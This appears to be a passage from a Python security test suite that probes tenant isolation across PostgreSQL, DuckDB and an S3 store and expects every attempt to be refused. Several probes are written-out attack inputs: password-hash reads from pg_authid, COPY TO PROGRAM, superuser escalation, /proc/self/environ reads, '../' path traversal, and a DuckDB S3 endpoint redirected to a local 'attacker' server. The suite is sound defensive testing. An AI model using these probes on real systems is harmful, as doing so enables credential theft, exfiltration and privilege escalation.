"""The attempts: every one must be refused, and refused for the right reason.

Each entry names the fault (faults.py) on which it must succeed. The SQL guard of the
application is not here on purpose: these attempts run where it has already failed.
"""

from __future__ import annotations

import contextlib
import enum
import re
import socket
import tempfile
import threading
from collections.abc import Callable, Iterator
from dataclasses import dataclass
from pathlib import Path
from typing import Any

import duckdb
import psycopg
from botocore.exceptions import ClientError

import faults
from stand import Setup, closing


class Verdict(enum.StrEnum):
    DENIED = "denied"
    LEAK = "through"  # what must be refused went through
    UNCLEAR = "unclear"  # failed, but not because it was refused: proves nothing


@dataclass(frozen=True)
class Result:
    verdict: Verdict
    detail: str


@dataclass(frozen=True)
class Attempt:
    id: str
    area: str
    run: Callable[[Setup], Result]
    fault: faults.Fault


REFUSED_DUCKDB = re.compile(
    r"disabled (?:by|through) configuration|configuration has been locked|"
    r"unredacted secrets is disabled|attached in read-only mode|read-only|"
    r"permission denied|HTTP 403|must be superuser|URL parameters are disabled|"
    r"Expected a single SELECT statement|statement must be at the top level",
    re.IGNORECASE,
)
REFUSED_SQLSTATE = {"42501", "28000", "28P01"}
REFUSED_S3 = {"AccessDenied", "403", "Forbidden", "SignatureDoesNotMatch"}


def short(value: object) -> str:
    return " ".join(str(value).split())[:300]


def judge_error(error: Exception) -> Result:
    """Refused, or merely broken?"""
    text = short(error)
    if isinstance(error, duckdb.Error):
        refused = isinstance(error, duckdb.PermissionException) or REFUSED_DUCKDB.search(str(error))
    elif isinstance(error, psycopg.Error):
        refused = error.sqlstate in REFUSED_SQLSTATE or (
            error.sqlstate is None and "permission denied" in text
        )
    elif isinstance(error, ClientError):
        refused = error.response["Error"]["Code"] in REFUSED_S3
    else:
        raise error
    if "is encrypted, but" in text or "not a DuckDB extension" in text:
        return Result(Verdict.LEAK, f"the file was opened: {text}")
    return Result(Verdict.DENIED if refused else Verdict.UNCLEAR, text)


# --- PostgreSQL, with the login of the role -------------------------------------------------


def pg_attempt(
    sql: str, where: str = "own", rows: bool = False, params: Callable[[Setup], dict] | None = None
) -> Callable[[Setup], Result]:
    """Runs SQL in the database of the own or the foreign set and rolls it back."""

    def run(setup: Setup) -> Result:
        code = setup.own if where == "own" else setup.foreign
        own, foreign = setup.set(setup.own), setup.set(setup.foreign)
        text = sql.format(
            own=own["schema"], foreign=foreign["schema"], user=setup.entry["pg_user"],
            admin=setup.stand["postgres"]["admin_user"],
            password=setup.entry["pg_password"], **(params(setup) if params else {}),
        )  # fmt: skip
        try:
            with closing(setup.pg(setup.set(code)["database"])) as con:
                con.execute("SET TRANSACTION READ WRITE")
                cursor = con.execute(text)  # type: ignore[call-overload]
                found = cursor.fetchall() if cursor.description else []
                con.rollback()
        except psycopg.Error as error:
            return judge_error(error)
        if rows and not found:
            return Result(Verdict.UNCLEAR, "no error and no rows")
        return Result(Verdict.LEAK, short(found or cursor.statusmessage))

    return run


def pg_other_databases(setup: Setup) -> Result:
    """No database outside the sets of the role lets it in."""
    allowed = {setup.set(code)["database"] for code in setup.entry["sets"]}
    with closing(setup.pg_admin(setup.set(setup.own)["database"])) as admin:
        names = [row[0] for row in admin.execute("SELECT datname FROM pg_database").fetchall()]
    entered, refused = [], []
    for name in sorted(set(names) - allowed - {"template0"}):
        try:
            setup.pg(name).close()
            entered.append(name)
        except psycopg.Error as error:
            result = judge_error(error)
            if result.verdict is Verdict.UNCLEAR:
                return result
            refused.append(name)
    if entered:
        return Result(Verdict.LEAK, f"connected to {entered}")
    # Without names and number: they are the knowledge of the administrator, not of the role.
    return Result(Verdict.DENIED if refused else Verdict.UNCLEAR, "all others refused")


def pg_encryption_key(setup: Setup) -> Result:
    result = pg_attempt("SELECT encryption_key FROM {foreign}.ducklake_data_file LIMIT 1",
                        "foreign", rows=True)(setup)  # fmt: skip
    return result if result.verdict is not Verdict.LEAK else Result(Verdict.LEAK, "key was read")


def pg_other_queries(setup: Setup) -> Result:
    """The text of a query of another login, which may quote foreign values."""
    with closing(setup.pg_admin(setup.set(setup.own)["database"])) as admin:
        admin.execute("SELECT 'canary-of-another-login'")
        with closing(setup.pg(setup.set(setup.own)["database"])) as con:
            try:
                row = con.execute(
                    "SELECT count(*) FROM pg_stat_activity WHERE query LIKE "
                    "'%canary-of-another%' AND pid <> pg_backend_pid()"
                ).fetchone()
            except psycopg.Error as error:
                return judge_error(error)
    seen = bool(row and row[0])
    return Result(Verdict.LEAK if seen else Verdict.DENIED, f"canary visible: {seen}")


def pg_row_transaction_ids(setup: Setup) -> Result:
    """The hidden columns of a row hold the number of the transaction that wrote it.

    These numbers count the writes of the whole server, foreign ones included.
    """
    own = setup.set(setup.own)
    refused, read = 0, []
    with closing(setup.pg(own["database"])) as con:
        con.autocommit = True
        tables = con.execute(
            "SELECT n.nspname, c.relname FROM pg_class c JOIN pg_namespace n ON n.oid = "
            "c.relnamespace WHERE c.relkind = 'r' AND n.nspname IN ('pg_catalog', %s) ORDER BY 2",
            (own["schema"],),
        ).fetchall()
        for schema, table in tables:
            for column in ("xmin", "xmax"):
                query = psycopg.sql.SQL("SELECT {} FROM {} LIMIT 1").format(
                    psycopg.sql.Identifier(column), psycopg.sql.Identifier(schema, table)
                )
                try:
                    con.execute(query).fetchall()
                    read.append(f"{table}.{column}")
                except psycopg.Error as error:
                    if judge_error(error).verdict is not Verdict.DENIED:
                        return judge_error(error)
                    refused += 1
    if read:
        return Result(Verdict.LEAK, f"{len(read)} columns: {short(read)}")
    return Result(Verdict.DENIED if refused else Verdict.UNCLEAR, f"{refused} columns refused")


def pg_database_by_number(setup: Setup) -> Result:
    """No function tells the number of a foreign database from one that does not exist.

    Every function that takes a number is asked, also with a second argument.
    """
    second = {"26": "", "26 25": ", 'CONNECT'", "26 26": ", 0", "26 21": ", 1::int2"}
    foreign, missing = setup.set(setup.foreign)["database"], (4000000000, 4000000001)
    told, asked = [], 0
    with closing(setup.pg_admin(foreign)) as admin:
        row = admin.execute("SELECT oid FROM pg_database WHERE datname = current_database()")
        number = row.fetchone()[0]  # type: ignore[index]
    with closing(setup.pg(setup.set(setup.own)["database"])) as con:
        con.autocommit = True
        functions = con.execute(
            "SELECT DISTINCT proname, proargtypes::text FROM pg_proc WHERE prokind = 'f' AND "
            "pronamespace = 'pg_catalog'::regnamespace AND proargtypes::text = ANY (%s) AND "
            "prorettype NOT IN ('void'::regtype, 'internal'::regtype) AND "
            "has_function_privilege(oid, 'EXECUTE') AND proname !~ 'lock|terminate|cancel' "
            "ORDER BY 1, 2",
            (list(second),),
        ).fetchall()
        for name, types in functions:
            answers = []
            for value in (number, *missing):
                query = f"SELECT x::text FROM {name}({value}::oid{second[types]}) x"
                try:
                    answer = str(con.execute(query).fetchall())  # type: ignore[call-overload]
                except psycopg.Error as error:
                    answer = short(error)
                answers.append(answer.replace(str(value), "<number>"))
            asked += 1
            # Two missing numbers with two answers: it only computes with the number.
            if answers[0] != answers[1] == answers[2]:
                told.append(name)
        try:  # the tablespace of all databases lists them
            listed = con.execute("SELECT pg_tablespace_databases(1663)").fetchall()
            if (number,) in listed:
                told.append("pg_tablespace_databases")
        except psycopg.Error as error:
            if judge_error(error).verdict is Verdict.UNCLEAR:
                return judge_error(error)
    if told:
        return Result(Verdict.LEAK, f"told by {told}")
    return Result(Verdict.DENIED if asked else Verdict.UNCLEAR, f"{asked} functions tell nothing")


def pg_role_by_number(setup: Setup) -> Result:
    """The type regrole turns a number into the name of a role, without any right."""
    with closing(setup.pg(setup.set(setup.own)["database"])) as con:
        try:
            rows = con.execute(
                "SELECT n::oid::regrole::text FROM generate_series(16384, 30000) n "
                "WHERE n::oid::regrole::text !~ '^[0-9]+$'"
            ).fetchall()
        except psycopg.Error as error:
            return judge_error(error)
    others = sorted({row[0] for row in rows} - {setup.entry["pg_user"]})
    return Result(Verdict.LEAK if others else Verdict.DENIED, f"{len(others)} roles: {others}")


def pg_database_name_guess(setup: Setup) -> Result:
    """The refusal of a foreign database must read like the one of a missing database."""
    answers = []
    for name in (setup.set(setup.foreign)["database"], "k2_missing"):
        try:
            setup.pg(name).close()
            answers.append("connected")
        except psycopg.Error as error:
            answers.append(short(error).rpartition("FATAL:")[2].replace(name, "<name>").strip())
    verdict = Verdict.DENIED if answers[0] == answers[1] else Verdict.LEAK
    return Result(verdict, f"existing: {answers[0]}; missing: {answers[1]}")


PG = "postgresql"
PG_READ = {
    "foreign_files": "SELECT * FROM {foreign}.ducklake_data_file",
    "foreign_columns": "SELECT * FROM {foreign}.ducklake_column",
    "foreign_statistics": "SELECT * FROM {foreign}.ducklake_file_column_stats",
    "foreign_table_names": "SELECT * FROM {foreign}.ducklake_table",
    "foreign_snapshots": "SELECT * FROM {foreign}.ducklake_snapshot_changes",
    "foreign_copy_out": "COPY {foreign}.ducklake_table TO STDOUT",
}
PG_WRITE = {
    "insert": "INSERT INTO {own}.ducklake_metadata (key, value) VALUES ('k2', 'k2')",
    "update": "UPDATE {own}.ducklake_snapshot SET next_file_id = next_file_id",
    "delete": "DELETE FROM {own}.ducklake_data_file",
    "truncate": "TRUNCATE {own}.ducklake_data_file",
    "drop": "DROP TABLE {own}.ducklake_data_file CASCADE",
    "create_in_catalog": "CREATE TABLE {own}.k2 (a int)",
    "create_in_public": "CREATE TABLE public.k2 (a int)",
    "create_temporary": "CREATE TEMPORARY TABLE k2 (a int)",
    "create_schema": "CREATE SCHEMA k2",
    "exclusive_lock": "LOCK TABLE {own}.ducklake_snapshot IN ACCESS EXCLUSIVE MODE",
    "large_object": "SELECT lo_from_bytea(0, 'k2')",
}
PG_RIGHTS = {
    "set_role": 'SET ROLE "{admin}"',
    "set_session": 'SET SESSION AUTHORIZATION "{admin}"',
    "become_superuser": "ALTER ROLE {user} SUPERUSER",
    # Any login may do these two to itself: only the session it can reach can stop them.
    "own_setting": "ALTER ROLE {user} SET work_mem = '65MB'",
    "own_password": "ALTER ROLE {user} PASSWORD '{password}'",
    "join_group": "GRANT pg_read_all_data TO {user}",
    "create_role": "CREATE ROLE k2_role LOGIN",
    "take_ownership": "ALTER SCHEMA {own} OWNER TO {user}",
    "create_extension": "CREATE EXTENSION file_fdw SCHEMA {own}",
    "security_definer": (
        "CREATE FUNCTION {own}.k2() RETURNS int LANGUAGE sql SECURITY DEFINER AS 'SELECT 1'"
    ),
}
PG_SERVER = {
    "password_hashes": "SELECT rolname, rolpassword FROM pg_authid",
    "server_file": "SELECT pg_read_file('PG_VERSION')",
    "server_directory": "SELECT pg_ls_dir('.')",
    "server_program": "COPY (SELECT 1) TO PROGRAM 'cat > /dev/null'",
    "column_samples": "SELECT * FROM pg_statistic LIMIT 1",
}


def pg_attempts() -> list[Attempt]:
    found = [
        Attempt("pg.other_databases", PG, pg_other_databases, faults.superuser),
        Attempt("pg.foreign_encryption_key", PG, pg_encryption_key, faults.foreign_grant),
        Attempt("pg.row_transaction_ids", PG, pg_row_transaction_ids, faults.superuser),
        Attempt("pg.database_by_number", PG, pg_database_by_number, faults.shared_names),
        Attempt("pg.role_by_number", PG, pg_role_by_number, faults.none),
        Attempt("pg.database_name_guess", PG, pg_database_name_guess, faults.none),
        Attempt("pg.other_queries", PG, pg_other_queries, faults.superuser),
    ]
    for name, sql in PG_READ.items():
        if name == "foreign_copy_out":
            continue
        run = pg_attempt(sql, "foreign", rows=True)
        found.append(Attempt(f"pg.{name}", PG, run, faults.foreign_grant))
    for name, sql in (PG_WRITE | PG_RIGHTS).items():
        found.append(Attempt(f"pg.{name}", PG, pg_attempt(sql), faults.superuser))
    for name, sql in PG_SERVER.items():
        run = pg_attempt(sql, rows="PROGRAM" not in sql)
        found.append(Attempt(f"pg.{name}", PG, run, faults.superuser))
    return found


# --- DuckDB, in the session of the role -----------------------------------------------------


def names(setup: Setup, scratch: str) -> dict[str, Any]:
    """What the SQL templates below may refer to."""
    own, foreign = setup.set(setup.own), setup.set(setup.foreign)
    bucket = f"s3://{setup.bucket}/"
    foreign_key = setup.file(setup.foreign)
    schema, table = setup.table(setup.own)
    return {
        "own": setup.own,
        "own_path": own["data_path"].rstrip("/"),
        "own_table": f'{setup.own}."{schema}"."{table}"',
        "own_meta": f"__ducklake_metadata_{setup.own}",
        "own_dsn": setup.dsn(setup.own),
        "own_schema": own["schema"],
        "table": table,
        "foreign_path": foreign["data_path"].rstrip("/"),
        "foreign_file": bucket + foreign_key,
        "foreign_dots": f"{own['data_path'].rstrip('/')}/../"
        + "../" * setup.prefix(setup.own).strip("/").count("/")
        + foreign_key,
        "foreign_http": f"http://{setup.stand['s3']['endpoint']}/{setup.bucket}/{foreign_key}",
        "foreign_dsn": setup.dsn(setup.foreign),
        "foreign_schema": foreign["schema"],
        "scratch": scratch,
    }


def duck_attempt(
    sql: str, rows: bool = False, locked: bool = True, prepare: str = ""
) -> Callable[[Setup], Result]:
    """Runs one statement in a new session. `rows`: only an answer with rows is a leak."""

    def run(setup: Setup) -> Result:
        if not locked:
            setup = setup.changed(hardened=False)
        with tempfile.TemporaryDirectory() as scratch, closing(setup.duck()) as con:
            (Path(scratch) / "secret.txt").write_text("local file")
            (Path(scratch) / "secret.csv").write_text("a,b\n1,2\n")
            (Path(scratch) / "k2probe.duckdb_extension").write_bytes(b"\0" * 4096)
            values = names(setup, scratch)
            try:
                if prepare:
                    setup.sql(con, prepare.format(**values))
                found = setup.sql(con, sql.format(**values))
            except duckdb.Error as error:
                return judge_error(error)
        if rows and not found:
            return Result(Verdict.UNCLEAR, "no error and no rows")
        return Result(Verdict.LEAK, short(found))

    return run


def duck_write(sql: str) -> Callable[[Setup], Result]:
    """A write to the own catalog; a write that went through is rolled back."""

    def run(setup: Setup) -> Result:
        with closing(setup.duck()) as con:
            try:
                con.execute("BEGIN")
                setup.sql(con, sql.format(**names(setup, "/nonexistent")))
            except duckdb.Error as error:
                return judge_error(error)
            finally:
                con.execute("ROLLBACK")
        return Result(Verdict.LEAK, "the statement went through")

    return run


CREDENTIAL_SOURCES = (
    "SELECT * FROM duckdb_secrets()",
    "SELECT * FROM duckdb_secrets(redact = false)",
    "SELECT * FROM duckdb_databases()",
    "SELECT * FROM duckdb_settings()",
    "SELECT * FROM duckdb_views()",
    "SELECT * FROM duckdb_logs()",
    "SELECT * FROM duckdb_logs",
    "SELECT * FROM duckdb_databases",
    "SHOW DATABASES",
    "SELECT * FROM pragma_database_list",
    "SHOW ALL TABLES",
    "SELECT * FROM which_secret('s3://{bucket}/x', 's3')",
    "ATTACH 'ducklake:postgres:host=127.0.0.1 port=1 dbname=x' AS k2_broken",
    "SELECT * FROM read_text('/proc/self/environ')",
    "SELECT * FROM read_text('/proc/self/cmdline')",
)


def duck_credentials(setup: Setup) -> Result:
    """Looks for the password and the S3 secret of the role in everything the session shows."""
    secrets = {"password": setup.entry["pg_password"], "S3 secret": setup.entry["s3_secret"]}
    shown = []
    schema, table = setup.table(setup.own)
    with closing(setup.duck()) as con:
        with contextlib.suppress(duckdb.Error):  # then duckdb_logs() below may know more
            setup.sql(con, "CALL enable_logging(level = 'trace')")
        con.execute(f'SELECT count(*) FROM {setup.own}."{schema}"."{table}"').fetchall()
        for source in CREDENTIAL_SOURCES:
            try:
                text = str(setup.sql(con, source.format(bucket=setup.bucket)))
            except duckdb.Error as error:
                text = str(error)
            shown += [f"{name} in {source}" for name, value in secrets.items() if value in text]
    if shown:
        return Result(Verdict.LEAK, short(shown))
    return Result(Verdict.DENIED, f"not in {len(CREDENTIAL_SOURCES)} places")


REFUSAL = b"HTTP/1.1 403 Forbidden\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"


@contextlib.contextmanager
def attacker() -> Iterator[tuple[str, list[bytes]]]:
    """A server of the attacker: its address and what it was sent."""
    received: list[bytes] = []
    finished = threading.Event()

    def answer(listener: socket.socket) -> None:
        while not finished.is_set():
            try:
                peer, _ = listener.accept()
            except TimeoutError:
                continue
            with peer:
                received.append(peer.recv(4096))
                peer.sendall(REFUSAL)

    with socket.create_server(("127.0.0.1", 0)) as listener:
        listener.settimeout(0.2)
        thread = threading.Thread(target=answer, args=(listener,), daemon=True)
        thread.start()
        try:
            yield f"127.0.0.1:{listener.getsockname()[1]}", received
        finally:
            finished.set()
            thread.join(3)


def duck_redirect(by_secret: bool) -> Callable[[Setup], Result]:
    """Sends a value the role can read to a server of the attacker.

    The path stays under the allowed s3:// directory; only its endpoint is another one.
    """

    def run(setup: Setup) -> Result:
        with attacker() as (address, received), closing(setup.duck()) as con:
            values = names(setup, "")
            path = f"{values['own_path']}/stolen-value.parquet"
            try:
                if by_secret:
                    setup.sql(
                        con,
                        f"CREATE SECRET k2_redirect (TYPE s3, KEY_ID 'a', SECRET 'b', "
                        f"ENDPOINT '{address}', URL_STYLE 'path', USE_SSL false, "
                        f"SCOPE '{values['own_path']}')",
                    )
                else:
                    with contextlib.suppress(duckdb.Error):
                        setup.sql(con, "SET s3_enable_deprecated_url_parameters = true")
                    path += f"?s3_endpoint={address}&s3_use_ssl=false&s3_url_style=path"
                setup.sql(con, f"SELECT size FROM read_blob('{path}')")
                refusal = Result(Verdict.UNCLEAR, "no error and no connection")
            except duckdb.Error as error:
                refusal = judge_error(error)
        if any(b"stolen-value" in request for request in received):
            return Result(Verdict.LEAK, f"received elsewhere: {short(received[0][:80])}")
        return refusal

    return run


def duck_persistent_secret(setup: Setup) -> Result:
    """A secret on disk would be loaded by every later session, also of another role."""
    result = duck_attempt(
        "CREATE PERSISTENT SECRET k2_probe IN local_file (TYPE s3, KEY_ID 'a', SECRET 'b', "
        "SCOPE 's3://k2-nothing/')"
    )(setup)
    if result.verdict is Verdict.LEAK:
        with closing(setup.duck_admin([])) as con:
            con.execute("DROP PERSISTENT SECRET k2_probe")
    return result


DUCK = "duckdb"
# Both with the lock and without it: without it only the rights of the store are left.
DUCK_FOREIGN_FILES = {
    "read_blob": "SELECT size FROM read_blob('{foreign_file}')",
    "read_text": "SELECT size FROM read_text('{foreign_file}')",
    "read_parquet": "SELECT * FROM read_parquet('{foreign_file}') LIMIT 1",
    "parquet_metadata": "SELECT * FROM parquet_file_metadata('{foreign_file}')",
    "plain_http": "SELECT size FROM read_blob('{foreign_http}')",
    "glob": "SELECT * FROM glob('{foreign_path}/**')",
}
DUCK_LOCAL = {
    "read_text": "SELECT content FROM read_text('{scratch}/secret.txt')",
    "read_csv": "SELECT * FROM read_csv('{scratch}/secret.txt', header = false)",
    "file_url": "SELECT content FROM read_text('file://{scratch}/secret.txt')",
    "replacement_scan": "SELECT * FROM '{scratch}/secret.csv'",
    "glob": "SELECT * FROM glob('{scratch}/*')",
    "environment": "SELECT size FROM read_text('/proc/self/environ')",
}
DUCK_STATEMENTS = {
    "copy_local": "COPY (SELECT 1) TO '{scratch}/out.csv'",
    "export": "EXPORT DATABASE '{scratch}/export'",
    "attach_memory": "ATTACH ':memory:' AS k2",
    "attach_file": "ATTACH '{scratch}/new.db' AS k2",
    # An extension is native code: whoever loads one owns the process.
    "install": "INSTALL '{scratch}/k2probe.duckdb_extension'",
    "load": "LOAD '{scratch}/k2probe.duckdb_extension'",
    "setting_threads": "SET threads = 1",
    "setting_unlock": "SET lock_configuration = false",
    "setting_directories": "SET allowed_directories = ['/']",
    "pragma": "PRAGMA memory_limit = '1GB'",
}
DUCK_WRITES = {
    "insert": "INSERT INTO {own_table} SELECT * FROM {own_table} LIMIT 20",
    "delete": "DELETE FROM {own_table}",
    "drop": "DROP TABLE {own_table}",
    "create_table": "CREATE TABLE {own}.k2 (a INTEGER)",
    "metadata_table": (
        "INSERT INTO {own_meta}.{own_schema}.ducklake_metadata (key, value) VALUES ('k2', 'k2')"
    ),
    "set_option": "CALL {own}.set_option('parquet_compression', 'zstd')",
}


def duck_attempts() -> list[Attempt]:
    found = [
        Attempt("duck.credentials", DUCK, duck_credentials, faults.everything),
        Attempt("duck.persistent_secret", DUCK, duck_persistent_secret, faults.unlocked),
        Attempt("duck.redirect_by_secret", DUCK, duck_redirect(by_secret=True), faults.unlocked),
        Attempt("duck.redirect_by_url", DUCK, duck_redirect(by_secret=False), faults.unlocked),
        Attempt(
            "duck.dots", DUCK,
            duck_attempt("SELECT size FROM read_blob('{foreign_dots}')", rows=True),
            unlocked_loose_gateway,
        ),
        Attempt(
            "duck.dots_unlocked", DUCK,
            duck_attempt("SELECT size FROM read_blob('{foreign_dots}')", rows=True, locked=False),
            faults.loose_gateway,
        ),
        Attempt(
            "duck.copy_to_own_directory", DUCK,
            duck_attempt("COPY (SELECT 1 AS a) TO '{own_path}/k2-probe.csv'"),
            faults.store_admin,
        ),
        Attempt(
            "duck.copy_to_foreign_directory", DUCK,
            duck_attempt("COPY (SELECT 1 AS a) TO '{foreign_path}/k2-probe.csv'", locked=False),
            faults.store_admin,
        ),
        Attempt(
            "duck.attach_foreign_catalog", DUCK,
            duck_attempt(
                "SELECT table_name FROM duckdb_tables() WHERE database_name = 'k2'", rows=True,
                prepare="ATTACH 'ducklake:postgres:{foreign_dsn}' AS k2 (READ_ONLY, "
                "META_SCHEMA '{foreign_schema}')",
            ),
            faults.unlocked_foreign_grant,
        ),
        Attempt(
            "duck.attach_foreign_catalog_unlocked", DUCK,
            duck_attempt(
                "SELECT table_name FROM duckdb_tables() WHERE database_name = 'k2'", rows=True,
                locked=False,
                prepare="ATTACH 'ducklake:postgres:{foreign_dsn}' AS k2 (READ_ONLY, "
                "META_SCHEMA '{foreign_schema}')",
            ),
            faults.foreign_grant,
        ),
        Attempt(
            "duck.postgres_query_hashes", DUCK,
            duck_attempt(
                "SELECT * FROM postgres_query('{own_meta}', 'SELECT rolpassword FROM pg_authid')",
                rows=True,
            ),
            faults.superuser,
        ),
        Attempt(
            "duck.postgres_execute", DUCK,
            duck_attempt(
                "CALL postgres_execute('{own_meta}', 'COMMENT ON SCHEMA {own_schema} IS NULL')"
            ),
            faults.everything,
        ),
        Attempt(
            "duck.postgres_query_foreign", DUCK,
            duck_postgres_query_foreign, faults.foreign_grant,
        ),
    ]  # fmt: skip
    for name, sql in DUCK_FOREIGN_FILES.items():
        for locked in (True, False):
            fault = faults.unlocked_store_admin if locked else faults.store_admin
            if name == "plain_http":
                # No keys in a plain URL: only an open gateway would answer.
                fault = unlocked_loose_gateway if locked else faults.loose_gateway
            tail = "" if locked else "_unlocked"
            run = duck_attempt(sql, rows=True, locked=locked)
            found.append(Attempt(f"duck.foreign_{name}{tail}", DUCK, run, fault))
    for name, sql in DUCK_LOCAL.items():
        run = duck_attempt(sql, rows=True)
        found.append(Attempt(f"duck.local_{name}", DUCK, run, faults.unlocked))
    for name, sql in DUCK_STATEMENTS.items():
        found.append(Attempt(f"duck.{name}", DUCK, duck_attempt(sql), faults.unlocked))
    for name, sql in DUCK_WRITES.items():
        found.append(Attempt(f"duck.write_{name}", DUCK, duck_write(sql), faults.everything))
    return found


@faults.contextmanager
def unlocked_loose_gateway(setup: Setup) -> Any:
    with faults.unlocked(setup) as first, faults.loose_gateway(first) as second:
        yield second


def duck_postgres_query_foreign(setup: Setup) -> Result:
    """postgres_query runs over the connection the session already has.

    With one database for all sets a foreign schema is one name away. With one database per
    set PostgreSQL cannot reach another database at all, so a new connection is needed.
    """
    own, foreign = setup.set(setup.own), setup.set(setup.foreign)
    query = f"SELECT table_name FROM {foreign['schema']}.ducklake_table"
    if own["database"] == foreign["database"]:
        return duck_attempt(f"SELECT * FROM postgres_query('{{own_meta}}', '{query}')", rows=True)(
            setup
        )
    return duck_attempt(
        f"SELECT * FROM postgres_query('k2', '{query}')", rows=True, locked=False,
        prepare="ATTACH '{foreign_dsn}' AS k2 (TYPE postgres, READ_ONLY)",
    )(setup)  # fmt: skip


# --- the object store, with the keys of the role and without DuckDB -------------------------


def s3_attempt(
    call: Callable[[Any, Setup], Any],
    leaked: Callable[[Any], bool] = lambda _: True,
    also_refused: tuple[str, ...] = (),
    signed: bool = True,
    service: str = "s3",
) -> Callable[[Setup], Result]:
    def run(setup: Setup) -> Result:
        try:
            answer = call(setup.client(service, signed), setup)
        except ClientError as error:
            code = error.response["Error"]["Code"]
            if code in also_refused:
                return Result(Verdict.DENIED, short(error))
            return judge_error(error)
        if isinstance(answer, dict):
            answer.pop("ResponseMetadata", None)
        if leaked(answer):
            return Result(Verdict.LEAK, short(answer))
        return Result(Verdict.DENIED, f"empty answer: {short(answer)}")

    return run


def s3_write(call: Callable[[Any, Setup, str], Any]) -> Callable[[Setup], Result]:
    """Writes a probe object. The administrator checks and removes it, whatever was said."""

    def run(setup: Setup) -> Result:
        key = setup.prefix(setup.own) + "k2-probe"
        result = s3_attempt(lambda client, _: call(client, setup, key))(setup)
        admin = setup.client_admin()
        for code in (setup.own, setup.foreign):
            for name in setup.objects(code):
                if "k2-probe" in name:
                    admin.delete_object(Bucket=setup.bucket, Key=name)
                    return Result(Verdict.LEAK, f"{name} was written ({result.detail})")
        if result.verdict is Verdict.LEAK:
            return Result(Verdict.UNCLEAR, f"accepted, nothing written: {result.detail}")
        return result

    return run


def s3_delete(many: bool) -> Callable[[Setup], Result]:
    """Deletes an object of the own set that the administrator puts there for it."""

    def run(setup: Setup) -> Result:
        key = setup.prefix(setup.own) + "k2-victim"
        admin = setup.client_admin()
        admin.put_object(Bucket=setup.bucket, Key=key, Body=b"victim")
        client = setup.client()
        try:
            if many:
                answer = client.delete_objects(
                    Bucket=setup.bucket, Delete={"Objects": [{"Key": key}]}
                )
                refusal = Result(Verdict.DENIED, short(answer.get("Errors")))
            else:
                client.delete_object(Bucket=setup.bucket, Key=key)
                refusal = Result(Verdict.UNCLEAR, "accepted, but the object is still there")
        except ClientError as error:
            refusal = judge_error(error)
        if key not in setup.objects(setup.own):
            return Result(Verdict.LEAK, "the object is gone")
        admin.delete_object(Bucket=setup.bucket, Key=key)
        return refusal

    return run


def s3_existence(setup: Setup) -> Result:
    """The answer must not tell an existing foreign object from a missing one."""
    client, answers = setup.client(), []
    for key in (setup.file(setup.foreign), setup.prefix(setup.foreign) + "missing.parquet"):
        try:
            client.head_object(Bucket=setup.bucket, Key=key)
            answers.append("200")
        except ClientError as error:
            answers.append(error.response["Error"]["Code"])
    verdict = Verdict.DENIED if answers[0] == answers[1] else Verdict.LEAK
    return Result(verdict, f"existing {answers[0]}, missing {answers[1]}")


def s3_presigned(setup: Setup) -> Result:
    import urllib.error
    import urllib.request

    url = setup.client().generate_presigned_url(
        "get_object", Params={"Bucket": setup.bucket, "Key": setup.file(setup.foreign)}
    )
    try:
        with urllib.request.urlopen(url, timeout=10) as answer:
            return Result(Verdict.LEAK, f"{len(answer.read())} bytes")
    except urllib.error.HTTPError as error:
        return Result(Verdict.DENIED if error.code == 403 else Verdict.UNCLEAR, f"{error.code}")


def closed_ports(setup: Setup) -> Result:
    """Master, volume server and filer of the store ask nobody who they are."""
    ports = setup.stand.get("closed_ports", [])
    if not ports:
        return Result(Verdict.UNCLEAR, "the stand names no closed_ports, nothing was tried")
    opened = []
    for port in ports:
        host, _, number = port.rpartition(":")
        try:
            socket.create_connection((host, int(number)), timeout=3).close()
            opened.append(port)
        except OSError:
            continue
    if opened:
        return Result(Verdict.LEAK, f"open: {opened}")
    return Result(Verdict.DENIED, f"{len(ports)} ports closed")


def _foreign(setup: Setup) -> dict[str, str]:
    return {"Bucket": setup.bucket, "Key": setup.file(setup.foreign)}


def _names(answer: dict) -> bool:
    return any(answer.get(name) for name in ("Contents", "CommonPrefixes", "Versions", "Buckets"))


def s3_attempts() -> list[Attempt]:
    def dots(client: Any, setup: Setup) -> Any:
        up = "../" * setup.prefix(setup.own).strip("/").count("/") + "../"
        key = setup.prefix(setup.own) + up + setup.file(setup.foreign)
        return client.get_object(Bucket=setup.bucket, Key=key)

    reads = {
        "get_foreign": s3_attempt(lambda c, s: c.get_object(**_foreign(s))),
        "get_foreign_range": s3_attempt(
            lambda c, s: c.get_object(**_foreign(s), Range="bytes=0-3")
        ),
        "head_foreign": s3_attempt(lambda c, s: c.head_object(**_foreign(s))),
        "tags_foreign": s3_attempt(lambda c, s: c.get_object_tagging(**_foreign(s))),
        "presigned_foreign": s3_presigned,
        "list_bucket": s3_attempt(lambda c, s: c.list_objects_v2(Bucket=s.bucket), _names),
        "list_bucket_v1": s3_attempt(lambda c, s: c.list_objects(Bucket=s.bucket), _names),
        "list_directories": s3_attempt(
            lambda c, s: c.list_objects_v2(Bucket=s.bucket, Delimiter="/"), _names
        ),
        "list_foreign": s3_attempt(
            lambda c, s: c.list_objects_v2(Bucket=s.bucket, Prefix=s.prefix(s.foreign)), _names
        ),
        "list_versions": s3_attempt(lambda c, s: c.list_object_versions(Bucket=s.bucket), _names),
        "list_buckets": s3_attempt(lambda c, _: c.list_buckets(), _names),
    }
    writes = {
        "put": s3_write(lambda c, s, key: c.put_object(Bucket=s.bucket, Key=key, Body=b"x")),
        "put_foreign": s3_write(
            lambda c, s, _: c.put_object(
                Bucket=s.bucket, Key=s.prefix(s.foreign) + "k2-probe", Body=b"x"
            )
        ),
        "copy_foreign": s3_write(
            lambda c, s, key: c.copy_object(Bucket=s.bucket, Key=key, CopySource=_foreign(s))
        ),
        "multipart": s3_write(_multipart),
    }
    store = "store"
    found = [
        Attempt(f"s3.{name}", store, run, faults.store_admin)
        for name, run in (reads | writes).items()
    ]
    found += [
        Attempt("s3.delete", store, s3_delete(many=False), faults.store_admin),
        Attempt("s3.delete_many", store, s3_delete(many=True), faults.store_admin),
        Attempt("s3.create_bucket", store, s3_create_bucket, faults.store_admin),
        Attempt("s3.bucket_policy", store, s3_bucket_policy, faults.store_admin),
        Attempt(
            "s3.list_identities", store,
            s3_attempt(lambda c, _: c.list_users(), lambda a: bool(a["Users"]), service="iam"),
            faults.store_admin,
        ),
        Attempt("s3.dots", store, s3_attempt(dots, also_refused=("InvalidRequest",)),
                faults.loose_gateway),
        Attempt("s3.anonymous_foreign", store,
